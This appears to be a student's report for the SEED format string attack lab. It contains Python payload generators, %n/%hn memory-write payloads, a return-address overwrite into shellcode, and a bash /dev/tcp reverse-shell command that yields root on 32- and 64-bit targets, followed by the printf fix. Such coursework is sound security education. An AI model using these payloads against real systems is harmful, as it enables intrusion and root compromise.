# Lab 3: Format String Attack Lab

魏宇晴    12311043  

## 1. Environment

The experiments were performed in WSL Ubuntu using the supplied SEED Lab setup. The 32-bit target uses `-m32`, `-static`, and `-z execstack`; the 64-bit target uses `-z execstack`. Address randomization was disabled during the experiments.


## 2. Task 1: Crashing the Program

I supplied repeated `%s` conversions. Each `%s` treats a stack value as a pointer and attempts to dereference it. The program terminates with a segmentation fault, and `Returned properly` is absent.

![Task 1: program crash](screenshots/task1.png)

## 3. Task 2: Reading Memory

### 3.1 Task 2.A: Stack Data

The marker `0x12345678` was placed at the beginning of the input in little-endian form. Repeated `%08x.` conversions printed the marker at position 64, so the measured 32-bit argument offset was `k = 64`.

```python
N = 1500
content = bytearray(0x0 for i in range(N))
content[0:4]  =  (0x12345678).to_bytes(4,byteorder='little')
s = "%08x."*100
content[4:len(s)+4]  =  (s).encode('latin-1')
with open('../server-code/badfile', 'wb') as f:
    f.write(content)
```

![Task 2.A: marker position](screenshots/task2A.png)

### 3.2 Task 2.B: Heap Data

The secret string address printed by this build was `0x080af014`. Placing this address in little-endian form and dereferencing it with `%s` printed `A secret message`, proving that heap data was read.

```python
N = 1500
content = bytearray(0x0 for i in range(N))
content[0:4]  =  (0x080af014).to_bytes(4,byteorder='little')
s = "%.8x\n"*63 + "%s\n"
content[4:len(s)+4]  =  (s).encode('latin-1')
with open('../server-code/badfile', 'wb') as f:
    f.write(content)
```

![Task 2.B: secret message](screenshots/task2B.png)

## 4. Task 3: Modifying Memory

### 4.1 Task 3.A: Change to a Different Value

The target address is `0x080e3048`, placed at the front of the input so it occupies argument slot `k = 64`. After 63 `%08x.` conversions reach that slot, `%n` writes the number of characters printed so far into the target. The four address bytes at the front are also printed as ordinary characters, so the count is `4 + 63 × 9 = 571 = 0x23b`; the target changes from `0x11223344` to `0x0000023b`.

```python
N = 1500
K = 64
target = 0x080e3048

content = bytearray(0x0 for i in range(N))
content[0:4] = target.to_bytes(4, byteorder='little')
fmt = ("%08x." * (K - 1) + "%n").encode('latin-1')
content[4:4 + len(fmt)] = fmt

open('badfile', 'wb').write(content)
```

![Task 3.A: target changed](screenshots/task3A.png)

### 4.2 Task 3.B: Change to `0x5000`

The target must become exactly `0x5000 = 20480`. The code is the same as in Task 3.A except for one line, the format string: `fmt = ("%8x" * (K - 2) + "%19980x" + "%n").encode('latin-1')`. Field widths pad the output so that exactly 20480 characters are printed before `%n` runs: the four leading address bytes contribute 4, the 62 `%8x` conversions contribute `62 × 8 = 496`, and `%19980x` adds the remaining 19980, giving `4 + 496 + 19980 = 20480 = 0x5000`. The final target value is `0x00005000`.

![Task 3.B: target is 0x5000](screenshots/task3B_3.png)

### 4.3 Task 3.C: Change to `0xAABBCCDD`

A single `%n` would need to print 2864434397 characters (the full value `0xAABBCCDD`), which is impractical, so two `%hn` writes are used instead. The value is split into two 16-bit halves, `0xAABB` (high half) and `0xCCDD` (low half). The character count only grows, so the smaller half `0xAABB` is written first into `target + 2 = 0x080e304a`, then `0xCCDD` into `target = 0x080e3048`. A four-byte filler `JUNK` occupies the argument slot between the two addresses.

The twelve leading bytes print as text, giving `12 + 62 × 8 + 43199 = 43707 = 0xAABB`, written by the first `%hn`; `%8738x` then raises the count to `43707 + 8738 = 52445 = 0xCCDD`, written by the second `%hn`. The target becomes `0xaabbccdd`.

```python
N = 1500
K = 64
target = 0x080e3048

content = bytearray(0x0 for i in range(N))
content[0:4] = (target + 2).to_bytes(4, byteorder='little')
content[4:8] = b"JUNK"
content[8:12] = target.to_bytes(4, byteorder='little')
fmt = ("%8x" * (K - 2) + "%43199x" + "%hn" + "%8738x" + "%hn").encode('latin-1')
content[12:12 + len(fmt)] = fmt

open('badfile', 'wb').write(content)
```

![Task 3.C: target is 0xAABBCCDD](screenshots/task3C_3.png)

## 5. Task 4: Injecting Malicious Code

### 5.1 Stack Layout

For the run shown below, the program printed `buf = 0xffffbd30` and frame pointer `0xffffbc58`.

**Question 1.** The addresses marked in Figure 1 are:

The program prints the frame pointer inside `myprintf()`, which is `0xffffbc58`. The saved `ebp`
occupies that slot and the return address is four bytes higher, so the address marked ② is
`0xffffbc58 + 4 = 0xffffbc5c`. The address marked ③ is the first byte of `buf` in `main()`,
which is the same value the program prints as the input buffer's address: `0xffffbd30`.

**Question 2.** The argument pointer starts just above the format-string slot (mark ①), and the
buffer is reached by the 64th `%x`, which is found in Task 2.A.

![Task 4: stack layout and addresses](screenshots/task4A.png)

The shellcode is placed at `buf + 1200 = 0xffffc1e0` (red box in the stack-layout figure below). The return address `0xffffbc5c` is rewritten to `0xffffc1e0`, so `myprintf()` returns into the shellcode. This value is written as two 16-bit halves `0xc1e0` and `0xffff` in ascending order with two `%hn` conversions; the target addresses `0xffffbc5c` and `0xffffbc5e` sit at the front of the buffer (argument slots 64 and 66):

```text
\x5c\xbc\xff\xff JUNK \x5e\xbc\xff\xff   %8x×62   %49124x %hn %15903x %hn
```

The 12 leading bytes plus 62 `%8x` give 508 characters; `%49124x` pads to `0xc1e0` (49632), written by the first `%hn`; `%15903x` reaches `0xffff` (65535), written by the second `%hn`.

![Task 4: shellcode location in the stack layout](screenshots/task4B_2.png)

### 5.2 Shellcode Execution

The input buffer was filled with a NOP sled, the shellcode was placed in the buffer, and control was redirected to it. The success output confirms that the injected shellcode executed.

![Task 4: shellcode execution](screenshots/task4B.png)

### 5.3 Reverse Shell

The shellcode command string was changed to:

```bash
/bin/bash -i > /dev/tcp/127.0.0.1/9090 0<&1 2>&1
```

The listener received a connection and the shell ran with root privileges.

![Task 4: root reverse shell](screenshots/task4D.png)

## 6. Task 5: Attacking the 64-bit Program

### 6.1 Address Handling

On x86-64, user-space addresses contain zero bytes in their highest two bytes. Addresses were therefore placed after the active format string, and positional parameters such as `%157$hn` selected the address slots.

The runtime values were:

```text
buffer      = 0x00007fffffffd3a0
frame       = 0x00007fffffffd2f0
return_slot = 0x00007fffffffd2f8
shellcode   = 0x00007fffffffd7ec
```

The shellcode address was split into 16-bit halves:

```text
0xd7ec, 0xffff, 0x7fff, 0x0000
```

The nonzero halves were written with `%hn` using:

```text
%1$32767c%159$hn%1$22509c%157$hn%1$10259c%158$hn
```

![Task 5: 64-bit payload construction](screenshots/task5.3.png)

### 6.2 64-bit Root Reverse Shell

The payload returned into the 64-bit shellcode and connected back to the listener. The shell output confirms root privilege and x86-64 execution:

```text
uid=0(root) gid=0(root) groups=0(root),108(docker)
x86_64
```

![Task 5: 64-bit root reverse shell](screenshots/task5.1.png)

Together, these two screenshots demonstrate the 64-bit address handling, `%hn` writes, shellcode execution, reverse-shell connection, root privilege, and x86-64 architecture.

## 7. Task 6: Fixing the Vulnerability

The warning `format not a string literal and no format arguments` indicates that user input is being used as a format-string template. This permits conversions such as `%x`, `%s`, and `%n` to be interpreted.

The vulnerability was fixed by changing:

```diff
- printf(msg);
+ printf("%s", msg);
```

After recompilation, the warning disappears and the payload is printed literally, so the target remained `0x11223344`. The normal return message was present, showing that the attack no longer modified memory.

![Task 6: fixed program rejects the attack](screenshots/task6.3.png)

## 8. Observation

1. `%x` can expose values left in reused stack slots, which allows the argument offset and other stack data to be discovered through repeated format conversions.
2. The same payload bytes can first be printed as ordinary characters and later be interpreted as addresses, allowing the format string to control both the output count and the write targets.
3. `%hn` makes large writes practical by splitting them into 16-bit pieces, but recompilation or restarting the target can change stack and global addresses, so the relevant addresses and argument offset must be measured for each run.
